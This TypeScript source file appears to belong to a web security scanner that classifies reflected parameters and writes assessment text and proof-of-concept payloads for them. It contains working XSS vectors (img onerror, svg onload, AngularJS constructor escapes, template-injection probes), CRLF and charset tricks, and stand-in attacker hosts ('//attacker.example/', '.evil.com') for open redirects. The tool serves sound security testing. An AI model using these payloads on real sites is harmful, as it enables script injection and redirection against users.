import {
  type AnalyzedReflectedParameter,
  type SeverityTier,
  type RedirectPosition,
  SEVERITY_ORDER,
  type EncodingVariant,
  type ServerDecoder,
  type CaseFold,
  type JsTrap,
  type RawQueryCache,
} from "#core/types";
import { SCHEME_VARIANTS } from "#utils/scheme";

import { prettyPrintContext, toCanonical, CONTEXT } from "#analysis/contextMap";
import { arrivesAs, isAngularSink, jsSinkSeverity } from "#analysis/jsSink";
import { PAREN_FREE_CHARS } from "#core/constants";
import { CAIDO_CAPABILITIES, type TransportCapabilities } from "#core/transport";
import { SCRIPT_CLOSE_VIAS } from "#analysis/transforms";
import { mergeEncodedSignals, type EncodedSignalEntry } from "#analysis/mergeEncodedSignals";
import { getSubdomainBreakoutChars } from "#analysis/redirectAnalysis";
import { syntaxOfLabel } from "#analysis/ssti";
import { charsetMetaAssessment, charsetMetaPayload } from "#analysis/charsetMeta";
import { parseUrlControlLabel } from "#analysis/urlControl";
import { xmlSseAssessment, xmlSsePayload } from "#analysis/xmlSse";
import { jsonpAssessment, jsonpPayload } from "#analysis/jsonp";
import { attributeControlAssessment, attributeControlPayload } from "#analysis/attributeControl";

const SPACE = " ";
const LESS_THAN = "<";
const GREATER_THAN = ">";
const SLASH = "/";
const EQUALS = "=";
const DOUBLE_QUOTE = '"';
const SINGLE_QUOTE = "'";
const DOLLAR = "$";
const OPEN_BRACE = "{";
const BACKTICK = "`";
const AT_SIGN = "@";
const SEMICOLON = ";";
const CARRIAGE_RETURN = "\r";
const LINE_FEED = "\n";
const BACKSLASH = "\\";
const OPEN_PAREN = "(";
const STAR = "*";
const LINE_SEPARATOR = "\u2028";
const CLOSE_PAREN = ")";
const PARTIAL_MARK = "(partial)";
const HEADERS_ONLY_MARK = "headers only";
const CONTENT_TYPE_OVERRIDE_MARK = "content-type override";
const LOCATION_HEADER = "location";
const REFRESH_HEADER = "refresh";
const SET_COOKIE_HEADER = "set-cookie";
const CSP_HEADER = "content-security-policy";
const ACAO_HEADER = "access-control-allow-origin";
const INTERPOLATE_SINK = "$interpolate";
const CSTI_LABEL = "client-side template injection";
const FRAMEWORK_DIRECTIVE_LABEL = "framework directive";
const BOOTSTRAP_DATA_LABEL = "bootstrap html data attribute";
const LIBRARY_DATA_LABEL = "library data attribute";
const MIME_BODY_MARKUP_MARK = "(mime, body markup)";
const MIME_MARK = "(mime)";
const CHARSET_BODY_MARK = "(charset, body reflection)";
const CHARSET_MARK = "(charset)";
const TYPE_BODY_MARKUP_MARK = "(type, body markup)";
const FILENAME_BODY_MARK = "(filename, body reflection)";
const TYPE_MARK = "(type)";
const MIME_ANY_MARK = "(mime";
const MUSTACHE_OPEN = "{{";
const ERB_OUTPUT_OPEN = "<%=";
const UNDERSCORE_EJS_MARK = "underscore/ejs";
const ANGULARJS_MARK = ", angularjs)";
const KNOCKOUT_MARK = ", knockout)";
const HOST_SUFFIX = "host-suffix" satisfies RedirectPosition;

export { prettyPrintContext as canonicalizeContext };

export interface RequestContext {
  method: string;
  url: string;
  statusCode: number;
  contentType?: string | undefined;
  csp?: string | undefined;
  xcto?: string | undefined;
}

function tierLabel(tier: SeverityTier): string {
  return tier.charAt(0).toUpperCase() + tier.slice(1);
}

// A comment or regex literal in a JS response that a confirmed char ends (see
// JsResponseBodyPayloadGenerator), with a payload that runs code after it. The line
// breaks are given URL-encoded: a raw one cannot be shown in the report.
const INERT_ENDS = [
  { ch: "*/", what: "Block comment", payload: "*/alert(1)/*" },
  { ch: "\n", what: "Line comment", payload: "%0Aalert(1)//" },
  { ch: "\u2028", what: "Line comment", payload: "%E2%80%A8alert(1)//" },
];

function inertEnd(chars: string[]): { ch: string; what: string; payload: string } | undefined {
  return INERT_ENDS.find((end) => chars.includes(end.ch));
}

function formatChar(char: string): string {
  if (char === SPACE) {
    return "`space`";
  }
  if (char.length === 0) {
    return "`alphanumeric`";
  }
  if (char === LINE_FEED) {
    return "`\\n`";
  }
  if (char === LINE_SEPARATOR) {
    return "`U+2028`";
  }
  return `\`${char}\``;
}

function truncate(text: string, max: number): string {
  if (text.length <= max) {
    return text;
  }
  return text.slice(0, max - 1) + "…";
}

function escapeMarkdown(text: string): string {
  return text.replace(/[`|\\]/g, (char) => `\\${char}`);
}

function hasClosingTagBreakout(chars: string[]): boolean {
  return chars.some((char) => /^<\/[a-z]+>$/i.test(char));
}

// Contexts added for script data blocks and tag/attribute name positions. Kept apart from
// the main assessment/payload chains so those stay readable.
function scriptDataBlockAssessment(chars: string[]): string {
  if (chars.includes(LESS_THAN) && chars.includes(SLASH)) {
    return "Script data block escape via `</script>`";
  }
  if (chars.includes(LESS_THAN) && chars.includes(GREATER_THAN)) {
    return "Template script block: `<`/`>` inject markup into the rendered template";
  }
  return "Non-executable script block reflection (needs `</script>` escape)";
}

function nameOrDataBlockAssessment(canonical: string, chars: string[]): string | undefined {
  if (canonical === CONTEXT.SCRIPT_DATA_BLOCK) {
    return scriptDataBlockAssessment(chars);
  }
  if (canonical === CONTEXT.TAG_NAME) {
    return chars.includes(EQUALS)
      ? "Tag name control — element and handler injection"
      : "Tag name reflection";
  }
  if (canonical === CONTEXT.ATTRIBUTE_NAME) {
    return chars.includes(EQUALS)
      ? "Attribute name control — event handler injection"
      : "Attribute name reflection";
  }
  return undefined;
}

function scriptDataBlockPayload(chars: string[]): string | undefined {
  if (chars.includes(LESS_THAN) && chars.includes(SLASH)) {
    return `</script><svg onload=alert(1)>`;
  }
  return chars.includes(LESS_THAN) && chars.includes(GREATER_THAN)
    ? `<img src=x onerror=alert(1)>`
    : undefined;
}

// The separator a name payload splits its attributes with, when one arrives.
function nameSeparator(chars: string[]): string | undefined {
  const sep = [" ", "/", "\t", "\n"].find((char) => chars.includes(char));
  if (sep === undefined) {
    return undefined;
  }
  return sep === SLASH ? "/" : " ";
}

function tagNamePayload(chars: string[]): string | undefined {
  const sepText = nameSeparator(chars);
  if (sepText && chars.includes(EQUALS)) {
    return `img${sepText}src=x${sepText}onerror=alert(1)${sepText}x`;
  }
  return undefined;
}

function attributeNamePayload(chars: string[], context: string): string | undefined {
  const isPartial = context.toLowerCase().includes(PARTIAL_MARK);
  const sepText = nameSeparator(chars);
  if (sepText && chars.includes(EQUALS)) {
    return `x${sepText}onfocus=alert(1)${sepText}autofocus${sepText}x`;
  }
  if (!isPartial && chars.includes(EQUALS)) {
    return `onfocus=alert(1)`;
  }
  return undefined;
}

function nameOrDataBlockPayload(
  canonical: string,
  chars: string[],
  context: string,
): string | undefined {
  if (canonical === CONTEXT.SCRIPT_DATA_BLOCK) {
    return scriptDataBlockPayload(chars);
  }
  if (canonical === CONTEXT.TAG_NAME) {
    return tagNamePayload(chars);
  }
  if (canonical === CONTEXT.ATTRIBUTE_NAME) {
    return attributeNamePayload(chars, context);
  }
  return undefined;
}

// The quote a payload breaks out with: the one enclosing the value when the label names it
// ("Script String (')") and it arrives, else '"' before "'".
function breakingQuote(context: string, chars: string[]): string {
  const enclosing = /\((['"])\)/.exec(context)?.[1];
  if (enclosing && chars.includes(enclosing)) {
    return enclosing;
  }
  return chars.includes(DOUBLE_QUOTE) ? '"' : "'";
}

interface ReflectionInput {
  context: string;
  canonical: string;
  chars: string[];
  headers?: string[] | undefined;
  redirectPosition?: RedirectPosition | undefined;
  isJsResponse?: boolean | undefined;
}

function hasLtChar(chars: string[]): boolean {
  return chars.includes(LESS_THAN);
}

function hasQuoteChar(chars: string[]): boolean {
  return chars.includes(DOUBLE_QUOTE) || chars.includes(SINGLE_QUOTE);
}

function responseSplittingAssessment(context: string, chars: string[]): string {
  const via = chars.length ? ` via \`${String(chars[0])}\`` : "";
  if (context.toLowerCase().includes(CONTENT_TYPE_OVERRIDE_MARK)) {
    return (
      `CRLF injection${via}: the body cannot be replaced, but it echoes the value with a raw ` +
      "`<`, and an injected `Content-Type: text/html` comes after the server's: Chrome uses " +
      "the last Content-Type, so the echoed markup renders as HTML"
    );
  }
  return context.toLowerCase().includes(HEADERS_ONLY_MARK)
    ? `CRLF injection${via}: headers can be added, but not a body a browser renders ` +
        "(a second line break does not reach it, or the response redirects)"
    : `CRLF injection${via}: full response splitting, the body can be replaced`;
}

function jsUriAssessment(chars: string[]): string {
  const variant = chars.find((char) => SCHEME_VARIANTS.includes(char));
  if (variant) {
    return `Scheme control: \`${JSON.stringify(variant).slice(1, -1)}\` runs as javascript: at the start of the URL`;
  }
  return "JavaScript URI injection (direct XSS)";
}

function injectionAssessment({ canonical, context, chars }: ReflectionInput): string | undefined {
  if (canonical === CONTEXT.RESPONSE_SPLITTING) {
    return responseSplittingAssessment(context, chars);
  }
  if (canonical === CONTEXT.JS_URI) {
    return jsUriAssessment(chars);
  }
  if (canonical === CONTEXT.URL_CONTROL) {
    return urlControlAssessment(context);
  }
  if (canonical === CONTEXT.JS_SINK) {
    return jsSinkAssessment(context, chars);
  }
  return undefined;
}

function templateAssessment({ canonical, context }: ReflectionInput): string | undefined {
  if (canonical === CONTEXT.CSTI) {
    return cstiAssessment(context);
  }
  if (canonical === CONTEXT.SSTI) {
    return sstiAssessment(context);
  }
  if (canonical === CONTEXT.CONTENT_TYPE) {
    return contentTypeAssessment(context);
  }
  if (canonical === CONTEXT.CONTENT_DISPOSITION) {
    return dispositionAssessment(context);
  }
  return undefined;
}

function documentTypeAssessment({ canonical, context }: ReflectionInput): string | undefined {
  if (canonical === CONTEXT.CHARSET_SNIFFING || canonical === CONTEXT.META_TAG) {
    return charsetMetaAssessment(context) ?? context;
  }
  if (canonical === CONTEXT.XML || canonical === CONTEXT.EVENT_STREAM) {
    return xmlSseAssessment(context) ?? context;
  }
  return undefined;
}

function callbackAssessment({ canonical, context }: ReflectionInput): string | undefined {
  if (canonical === CONTEXT.JSONP_CALLBACK) {
    return jsonpAssessment(context) ?? context;
  }
  if (canonical === CONTEXT.ATTRIBUTE_CONTROL) {
    return attributeControlAssessment(context) ?? context;
  }
  return undefined;
}

function templateLiteralAssessment(chars: string[]): string {
  if (chars.includes(DOLLAR) && chars.includes(OPEN_BRACE)) {
    return "Template literal expression hole injection (direct execution)";
  }
  if (chars.includes(BACKTICK)) {
    return "Template literal breakout via backtick";
  }
  return "JS template literal reflection";
}

function jsInQuoteAssessment({ context, chars, isJsResponse }: ReflectionInput): string {
  const parts: string[] = [];
  if (hasQuoteChar(chars)) {
    parts.push(`String breakout via \`${breakingQuote(context, chars)}\``);
  }
  // In a standalone JS response the browser never parses HTML, so "</script>" is inert.
  if (hasLtChar(chars) && !isJsResponse) {
    parts.push("script escape via `<`");
  }
  if (parts.length) {
    return parts.join(", ");
  }
  return "Script string reflection, no breakout chars confirmed";
}

function jsAssessment({ chars, isJsResponse }: ReflectionInput): string {
  if (hasLtChar(chars) && !isJsResponse) {
    return "Script escape via `<`";
  }
  const ended = isJsResponse ? inertEnd(chars) : undefined;
  if (ended) {
    return `${ended.what} ended by ${formatChar(ended.ch)}: code execution`;
  }
  if (isJsResponse) {
    return "Reflection in executable script position (code execution)";
  }
  return "Script reflection, no breakout chars confirmed";
}

function scriptAssessment(input: ReflectionInput): string | undefined {
  const { canonical, chars } = input;
  if (canonical === CONTEXT.JS_TEMPLATE_LITERAL) {
    return templateLiteralAssessment(chars);
  }
  if (canonical === CONTEXT.JS_IN_QUOTE) {
    return jsInQuoteAssessment(input);
  }
  if (canonical === CONTEXT.JS) {
    return jsAssessment(input);
  }
  if (canonical === CONTEXT.EVENT_HANDLER) {
    if (chars.length > 0) {
      return "Event handler injection";
    }
    return "Event handler reflection, no chars confirmed";
  }
  if (canonical === CONTEXT.IMPORT_MAP || canonical === CONTEXT.IMPORT_MAP_STRING) {
    return "Import map injection — can redirect ES module imports";
  }
  return undefined;
}

function attributeAssessment({ canonical, context, chars }: ReflectionInput): string | undefined {
  if (canonical === CONTEXT.DATA_URI) {
    if (chars.length > 0) {
      return "Data URI injection in src/object/embed attribute";
    }
    return "Data URI reflection";
  }
  if (canonical === CONTEXT.ATTRIBUTE_IN_QUOTE) {
    if (hasQuoteChar(chars)) {
      return `Attribute breakout via \`${breakingQuote(context, chars)}\``;
    }
    return "Quoted attribute reflection, no quote breakout";
  }
  if (canonical === CONTEXT.ATTRIBUTE) {
    if (chars.includes(SPACE)) {
      return "Unquoted attribute injection";
    }
    return "Unquoted attribute reflection";
  }
  if (canonical === CONTEXT.DOM_CLOBBER) {
    return "DOM clobbering potential via id/name attribute";
  }
  return undefined;
}

function rawtextAssessment(chars: string[]): string {
  if (hasClosingTagBreakout(chars) && hasLtChar(chars)) {
    const tag = chars.find((char) => /^<\/[a-z]+>$/i.test(char)) ?? "</element>";
    return `Element escape via \`${tag}\` + tag injection`;
  }
  return "RAWTEXT/RCDATA element reflection (requires closing tag escape)";
}

function namespaceAssessment({ canonical, chars }: ReflectionInput): string | undefined {
  const hasLt = hasLtChar(chars);
  if (canonical === CONTEXT.RAWTEXT_ELEMENT) {
    return rawtextAssessment(chars);
  }
  if (canonical === CONTEXT.SVG_CONTEXT) {
    if (hasLt) {
      return "SVG namespace reflection — SVG-specific event handlers available";
    }
    return "SVG namespace reflection";
  }
  if (canonical === CONTEXT.MATH_CONTEXT) {
    if (hasLt) {
      return "MathML namespace reflection — mutation XSS vectors available";
    }
    return "MathML namespace reflection";
  }
  return undefined;
}

function markupAssessment({ canonical, chars }: ReflectionInput): string | undefined {
  const hasLt = hasLtChar(chars);
  if (canonical === CONTEXT.HTML_BASE_INJECTION) {
    if (hasLt) {
      return "`<base>` tag injection possible — can hijack relative script/form URLs";
    }
    return "Early HTML reflection before relative URLs";
  }
  if (canonical === CONTEXT.HTML) {
    if (hasLt) {
      return "Tag injection — reflected XSS or dangling-markup exfiltration";
    }
    return "HTML reflection, no tag injection chars";
  }
  if (canonical === CONTEXT.HTML_COMMENT) {
    return "HTML comment reflection";
  }
  return undefined;
}

function jsonScriptBlockAssessment(chars: string[], fallback: string): string {
  const hasLt = hasLtChar(chars);
  if (hasLt && chars.includes(SLASH)) {
    return "`</script>` breakout from JSON script block — full XSS";
  }
  if (hasLt) {
    return "JSON script block with `<` — tag injection after breakout";
  }
  return fallback;
}

function styleOrJsonAssessment({ canonical, chars }: ReflectionInput): string | undefined {
  if (canonical === CONTEXT.CSS || canonical === CONTEXT.CSS_IN_QUOTE) {
    if (chars.includes(AT_SIGN)) {
      return "CSS injection with @-rule support (data exfiltration via @import)";
    }
    return "Style injection";
  }
  if (canonical === CONTEXT.JSON_STRUCTURE) {
    return jsonScriptBlockAssessment(chars, "JSON structure injection");
  }
  if (canonical === CONTEXT.JSON_STRING) {
    return jsonScriptBlockAssessment(chars, "JSON string reflection (escaped)");
  }
  return undefined;
}

function isHeaderReflection({ canonical, headers }: ReflectionInput): boolean {
  return canonical === CONTEXT.RESPONSE_HEADER || Boolean(headers?.length);
}

function lowerHeaders(headers: string[] | undefined): string[] {
  return headers?.map((header) => header.toLowerCase()) ?? [];
}

function hasRedirectHeader(hdrLower: string[]): boolean {
  return hdrLower.includes(LOCATION_HEADER) || hdrLower.includes(REFRESH_HEADER);
}

function canBreakCookie(chars: string[]): boolean {
  return chars.includes(SEMICOLON) || chars.includes(CARRIAGE_RETURN) || chars.includes(LINE_FEED);
}

function headerAssessment(input: ReflectionInput): string | undefined {
  if (!isHeaderReflection(input)) {
    return undefined;
  }
  const { chars } = input;
  const hdrLower = lowerHeaders(input.headers);
  if (hasRedirectHeader(hdrLower)) {
    return redirectAssessment(input.redirectPosition, chars);
  }
  if (hdrLower.includes(SET_COOKIE_HEADER)) {
    return canBreakCookie(chars) ? "Cookie injection" : "Set-Cookie value reflection (no breakout)";
  }
  if (hdrLower.includes(CSP_HEADER)) {
    return "CSP bypass";
  }
  if (hdrLower.includes(ACAO_HEADER)) {
    return "CORS misconfiguration";
  }
  return "Response header reflection";
}

function generateAssessment(input: ReflectionInput): string {
  const stages = [
    (stageInput: ReflectionInput) =>
      nameOrDataBlockAssessment(stageInput.canonical, stageInput.chars),
    injectionAssessment,
    templateAssessment,
    documentTypeAssessment,
    callbackAssessment,
    scriptAssessment,
    attributeAssessment,
    namespaceAssessment,
    markupAssessment,
    styleOrJsonAssessment,
    headerAssessment,
  ];
  for (const stage of stages) {
    const assessment = stage(input);
    if (assessment !== undefined) {
      return assessment;
    }
  }
  return "Reflection detected";
}

// What a label ends with in parentheses, from the first "(" on its last line: "b) (c" for
// "a (b) (c)".
function parenthesisedSuffix(label: string): string | undefined {
  if (!label.endsWith(CLOSE_PAREN)) {
    return undefined;
  }
  const lastBreak = Math.max(
    label.lastIndexOf("\n"),
    label.lastIndexOf("\r"),
    label.lastIndexOf("\u2028"),
    label.lastIndexOf("\u2029"),
  );
  const open = label.indexOf("(", lastBreak + 1);
  const inner = open === -1 ? "" : label.slice(open + 1, -1);
  return inner.length > 0 ? inner : undefined;
}

function urlControlAssessment(context: string): string {
  const parsed = parseUrlControlLabel(context);
  if (!parsed) {
    return "URL control";
  }
  const what = parenthesisedSuffix(context) ?? "URL";
  if (parsed.position === "host") {
    return (
      `Host control: the value sets the host of the ${what} URL; a decimal IP host ` +
      `(\`2130706433\` is 127.0.0.1) needs no \`.\``
    );
  }
  if (parsed.position === "subdomain") {
    return `Subdomain control in the ${what} URL: the host stays under the site's domain`;
  }
  return `Path control in the ${what} URL on a fixed host (path traversal / CSPT gadget)`;
}

const SERVER_DECODING: Record<Exclude<ServerDecoder, CaseFold>, string> = {
  plus: '"+" as a space',
  url3: "a third layer of URL encoding",
  entity: "HTML entities",
  js: "JS escapes",
  nfkc: "Unicode compatibility forms (NFKC)",
  css: "CSS escapes",
  percentU: "%u escapes",
};

function serverDecodingLine(decoder: ServerDecoder): string {
  if (decoder === "lower") {
    return "**Server case:** the value reflects lower-cased\n";
  }
  if (decoder === "upper") {
    return (
      "**Server case:** the value reflects upper-cased: script must do without lowercase " +
      "letters, which an HTML attribute can carry as numeric character references " +
      "(`&#97;` for `a`)\n"
    );
  }
  return (
    `**Server decoding:** reflects only after the server decodes ` +
    `${SERVER_DECODING[decoder]} in the value\n`
  );
}

const ALERT_AS_REFERENCES = "&#97;&#108;&#101;&#114;&#116;";

// A test payload for a server that upper-cases the value: an `alert` an HTML attribute runs
// (an event handler or a javascript: URL) written as numeric character references. A value
// that already sits in such an attribute has every `alert` written so.
function caseSafe(payload: string, decoder: ServerDecoder | undefined, context: string): string {
  if (decoder !== "upper") {
    return payload;
  }
  const canonical = toCanonical(context);
  const isInAttribute = canonical === CONTEXT.JS_URI || canonical === CONTEXT.EVENT_HANDLER;
  if (isInAttribute) {
    return payload.replace(/alert\(/g, `${ALERT_AS_REFERENCES}(`);
  }
  return payload.replace(/(\bon[a-z]+=|javascript:)alert\(/gi, `$1${ALERT_AS_REFERENCES}(`);
}

type Variants = Record<string, EncodingVariant[]>;

// The form a test payload uses for a char: the first in catalogue order, a browser-layer one
// first (gap plan E8). Never a script close tag ("</SCRIPT>"), which stands for a whole tag.
function payloadForm(variants: EncodingVariant[] | undefined): string | undefined {
  const forms = (variants ?? []).filter((variant) => !SCRIPT_CLOSE_VIAS.has(variant.via));
  return (forms.find((variant) => variant.layer === "browser") ?? forms[0])?.form;
}

// A payload with each char that got through only in another form written in that form.
function inAlternateForms(payload: string, variants: Variants | undefined): string {
  return Array.from(payload)
    .map((char) => payloadForm(variants?.[char]) ?? char)
    .join("");
}

function inCode(char: string): string {
  return `\`${JSON.stringify(char).slice(1, -1)}\``;
}

function jsUnicodeEscape(char: string): string {
  return `\\u${char.charCodeAt(0).toString(HEX_RADIX).padStart(UNICODE_ESCAPE_DIGITS, "0")}`;
}
const HEX_RADIX = 16;
const UNICODE_ESCAPE_DIGITS = 4;
const CONTROL_NAMES: Record<string, string> = { "\t": "\\t", "\n": "\\n", "\r": "\\r" };

// Code in a table cell: a control char written as its JS escape (a backslash in the form is
// shown as is), "|" escaped, a backtick fenced by two.
function tableCode(raw: string): string {
  const text = raw
    // eslint-disable-next-line no-control-regex -- control chars are what is made visible
    .replace(/[\u0000-\u001f]/g, (char) => CONTROL_NAMES[char] ?? jsUnicodeEscape(char))
    .replace(/\|/g, "\\|");
  return text.includes(BACKTICK) ? `\`\` ${text} \`\`` : `\`${text}\``;
}

function variantsTable(variants: Variants): string {
  const rows = Object.entries(variants).flatMap(([char, forms]) =>
    forms.map(
      (variant) =>
        `| ${tableCode(char)} | ${tableCode(variant.form)} | ${variant.via} | ${variant.layer} |`,
    ),
  );
  if (!rows.length) {
    return "";
  }
  return (
    "\n**Encodings that got through:**\n\n| Char | Form | Encoding | Decoded by |\n" +
    `|---|---|---|---|\n${rows.join("\n")}\n`
  );
}

// Builds alert(1) from char codes: needs no quote, and runs on AngularJS 1.6+ (no sandbox).
const ANGULAR_ALERT =
  "constructor.constructor(toString().constructor.fromCharCode(97,108,101,114,116,40,49,41))()";

function angularSinkAssessment(sink: string, context: string, chars: string[]): string {
  const evaluated = `Script string is evaluated as an AngularJS expression by ${sink}`;
  const tier = jsSinkSeverity(context, chars);
  if (tier === "high") {
    return (
      `${evaluated}: a call and a property access arrive (${chars.map(inCode).join(", ")}). ` +
      `AngularJS before 1.6 needs a sandbox escape for its version`
    );
  }
  if (tier === "medium") {
    return `${evaluated}, but only part of a call chain arrives`;
  }
  if (sink.endsWith(INTERPOLATE_SINK)) {
    return `${evaluated}, but no \`{{\` arrives (gadget)`;
  }
  return `${evaluated}, but no call or property access char arrives (gadget)`;
}

function angularSinkPayload(context: string, chars: string[]): string | undefined {
  if (jsSinkSeverity(context, chars) !== "high") {
    return undefined;
  }
  const expression = /\(\$interpolate/.test(context) ? `{{${ANGULAR_ALERT}}}` : ANGULAR_ALERT;
  if (!/, quoted\)$/i.test(context)) {
    return expression;
  }
  const quote = arrivesAs(chars, '"') ? '"' : "'";
  return `${quote}-${expression}-${quote}`;
}

function htmlSinkAssessment(sink: string, context: string, chars: string[]): string {
  const shown = chars.map(inCode).join(", ");
  if (arrivesAs(chars, "<")) {
    return `Script string reaches ${sink}; \`<\` arrives at runtime (as ${shown}): DOM XSS`;
  }
  if (jsSinkSeverity(context, chars) === "high") {
    const where = `Script string reaches ${sink} inside a quoted attribute`;
    return `${where}; its quote arrives (as ${shown}): attribute breakout`;
  }
  return `Script string reaches ${sink}, but no \`<\` arrives at runtime (gadget)`;
}

function codeSinkAssessment(sink: string, context: string, chars: string[]): string {
  if (isAngularSink(sink)) {
    return angularSinkAssessment(sink, context, chars);
  }
  if (jsSinkSeverity(context, chars) !== "critical") {
    return `Script string is executed by ${sink}, but no quote or call char arrives (gadget)`;
  }
  if (!/, quoted\)$/i.test(context)) {
    return `Script string is executed as code by ${sink}`;
  }
  const shown = chars.map(inCode).join(", ");
  return `Script string is executed by ${sink}; its quote is breakable (${shown})`;
}

function urlSinkAssessment(sink: string, context: string, chars: string[]): string {
  if (/sink, host/i.test(context)) {
    return `Script string sets the host of the ${sink} navigation`;
  }
  const variant = chars.find((char) => SCHEME_VARIANTS.includes(char));
  if (variant) {
    return `Script string starts the ${sink} URL: ${inCode(variant)} runs as javascript:`;
  }
  return `Script string reaches the ${sink} URL, no scheme or host control (gadget)`;
}

function jsSinkAssessment(context: string, chars: string[]): string {
  const sink = /\(([^,)]+)/.exec(context)?.[1] ?? "a sink";
  if (/html sink/i.test(context)) {
    return htmlSinkAssessment(sink, context, chars);
  }
  if (/code sink/i.test(context)) {
    return codeSinkAssessment(sink, context, chars);
  }
  return urlSinkAssessment(sink, context, chars);
}

function htmlSinkPayload(context: string, chars: string[]): string | undefined {
  if (arrivesAs(chars, "<")) {
    return `<img src=x onerror=alert(1)>`;
  }
  if (jsSinkSeverity(context, chars) !== "high") {
    return undefined;
  }
  const quote = arrivesAs(chars, '"') ? '"' : "'";
  return `${quote} tabindex=1 autofocus onfocus=alert(1) x=${quote}`;
}

function codeSinkPayload(sink: string, context: string, chars: string[]): string | undefined {
  if (isAngularSink(sink)) {
    return angularSinkPayload(context, chars);
  }
  if (jsSinkSeverity(context, chars) !== "critical") {
    return undefined;
  }
  if (!/, quoted\)$/i.test(context)) {
    return `alert(1)`;
  }
  const quote = arrivesAs(chars, '"') ? '"' : "'";
  return `${quote}-alert(1)-${quote}`;
}

function urlSinkPayload(context: string, chars: string[]): string | undefined {
  if (/sink, host/i.test(context)) {
    return `//attacker.example/`;
  }
  const variant = chars.find((char) => SCHEME_VARIANTS.includes(char));
  return variant ? `${variant}alert(1)` : undefined;
}

function jsSinkPayload(context: string, chars: string[]): string | undefined {
  if (/html sink/i.test(context)) {
    return htmlSinkPayload(context, chars);
  }
  if (/code sink/i.test(context)) {
    const sink = /\(([^,)]+)/.exec(context)?.[1] ?? "";
    return codeSinkPayload(sink, context, chars);
  }
  return urlSinkPayload(context, chars);
}

function cstiAssessment(context: string): string {
  const inner = parenthesisedSuffix(context) ?? "";
  const lower = context.toLowerCase();
  if (lower.startsWith(CSTI_LABEL)) {
    return `Template expressions arrive inside a live ${inner} template: code execution`;
  }
  if (lower.startsWith(FRAMEWORK_DIRECTIVE_LABEL)) {
    const [attr, framework] = inner.split(", ");
    return `\`${String(attr)}\` is evaluated as a ${String(framework)} expression and \`(\` arrives: code execution`;
  }
  if (lower.startsWith(BOOTSTRAP_DATA_LABEL)) {
    return `\`${inner}\` is rendered as HTML (data-html=true) and \`<\` arrives`;
  }
  if (lower.startsWith(LIBRARY_DATA_LABEL)) {
    return `\`${inner}\` is read by a library that is not visibly active here (gadget)`;
  }
  return "`{{ }}` arrive, but no framework scope is visible (gadget)";
}

function contentTypeAssessment(context: string): string {
  const lower = context.toLowerCase();
  if (lower.includes(MIME_BODY_MARKUP_MARK)) {
    return (
      "The response MIME type can be set to text/html and a body reflection delivers `<`: " +
      "the body renders as HTML"
    );
  }
  if (lower.includes(MIME_MARK)) {
    return "The response MIME type can be set to text/html; no body reflection here delivers `<`";
  }
  if (lower.includes(CHARSET_BODY_MARK)) {
    return (
      "The response charset can be set to ISO-2022-JP while a value reaches the body: " +
      "escape sequences can hide markup from the server's encoding"
    );
  }
  if (lower.includes(CHARSET_MARK)) {
    return "The response charset can be set, but nothing else reaches the body (gadget)";
  }
  return "The value reaches the Content-Type parameters (gadget)";
}

function dispositionAssessment(context: string): string {
  const lower = context.toLowerCase();
  if (lower.includes(TYPE_BODY_MARKUP_MARK)) {
    return (
      "The disposition type can be set to `inline` and a body reflection delivers `<`: " +
      "the download renders as a page"
    );
  }
  if (lower.includes(FILENAME_BODY_MARK)) {
    return (
      "The saved file's name and extension are controlled while the body echoes a value: " +
      "reflected file download"
    );
  }
  if (lower.includes(TYPE_MARK)) {
    return "The disposition type is controlled, but the body carries no markup (gadget)";
  }
  return "The saved file's name is controlled, but nothing is echoed in the body (gadget)";
}

function dispositionPayload(context: string): string | undefined {
  const lower = context.toLowerCase();
  if (lower.includes(TYPE_BODY_MARKUP_MARK)) {
    return "inline";
  }
  if (lower.includes(FILENAME_BODY_MARK)) {
    return "setup.bat";
  }
  return undefined;
}

function contentTypePayload(context: string): string | undefined {
  const lower = context.toLowerCase();
  if (lower.includes(MIME_ANY_MARK)) {
    return "text/html";
  }
  if (lower.includes(CHARSET_BODY_MARK)) {
    return "ISO-2022-JP";
  }
  return undefined;
}

function sstiAssessment(context: string): string {
  const inner = parenthesisedSuffix(context) ?? "";
  const syntax = syntaxOfLabel(context);
  if (syntax) {
    return (
      `The server evaluated \`${syntax.open} ${syntax.close}\` arithmetic (${syntax.engines}): ` +
      "server-side template injection, usually code execution on the server"
    );
  }
  return (
    `A template engine fails on template syntax here (${inner}), but evaluated none of ` +
    "the probe expressions (gadget)"
  );
}

// A follow-up that narrows the engine family. Jinja2 repeats the string, Twig multiplies.
function sstiPayload(context: string): string | undefined {
  const syntax = syntaxOfLabel(context);
  if (!syntax) {
    return undefined;
  }
  if (syntax.open === MUSTACHE_OPEN) {
    return `{{7*'7'}}`;
  }
  return syntax.open === ERB_OUTPUT_OPEN ? `<%= 7*7 %>` : `${syntax.open}7*7${syntax.close}`;
}

function cstiPayload(context: string): string | undefined {
  const lower = context.toLowerCase();
  if (lower.includes(UNDERSCORE_EJS_MARK)) {
    return `<% alert(1) %>`;
  }
  if (lower.startsWith(CSTI_LABEL)) {
    return `{{constructor.constructor('alert(1)')()}}`;
  }
  if (lower.startsWith(BOOTSTRAP_DATA_LABEL)) {
    return `<img src=x onerror=alert(1)>`;
  }
  if (!lower.startsWith(FRAMEWORK_DIRECTIVE_LABEL)) {
    return undefined;
  }
  if (lower.includes(ANGULARJS_MARK)) {
    return `constructor.constructor('alert(1)')()`;
  }
  if (lower.includes(KNOCKOUT_MARK)) {
    return `text: alert(1)`;
  }
  return `alert(1)`;
}

function subdomainRedirectAssessment(chars: string[]): string {
  const breakouts = getSubdomainBreakoutChars(chars);
  if (breakouts.length > 0) {
    const charList = breakouts
      .map((char) => (char === BACKSLASH ? "`\\\\`" : `\`${char}\``))
      .join(", ");
    return `Open redirect — subdomain breakout via ${charList}`;
  }
  return "Subdomain injection";
}

function userinfoRedirectAssessment(chars: string[]): string {
  const breakout = getSubdomainBreakoutChars(chars)[0];
  if (breakout) {
    return `Open redirect — ${inCode(breakout)} ends the host before the site's \`@\``;
  }
  return "User name in the redirect URL: the browser still goes to the site's host";
}

// The assessment for a value in the scheme or authority of a redirect URL.
function authorityRedirectAssessment(
  position: RedirectPosition | undefined,
  chars: string[],
): string | undefined {
  switch (position) {
    case "full-url":
      return "Open redirect — full URL control";
    case "scheme":
      return "Scheme injection — protocol manipulation";
    case "host":
      return "Open redirect — host control";
    case HOST_SUFFIX:
      return "Open redirect — the value ends the host: `.evil.com` makes it an attacker's subdomain";
    case "subdomain":
      return subdomainRedirectAssessment(chars);
    case "userinfo":
      return userinfoRedirectAssessment(chars);
    default:
      return undefined;
  }
}

